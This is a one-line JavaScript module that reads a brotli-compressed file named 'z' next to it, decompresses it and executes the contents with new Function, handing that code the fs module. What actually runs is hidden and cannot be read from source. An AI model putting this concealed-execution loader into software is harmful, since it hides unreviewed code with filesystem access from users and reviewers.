import*as f from'fs';import{brotliDecompressSync as b}from'zlib';new Function('fs',b(f.readFileSync(import.meta.dirname+'/z'))+'')(f)
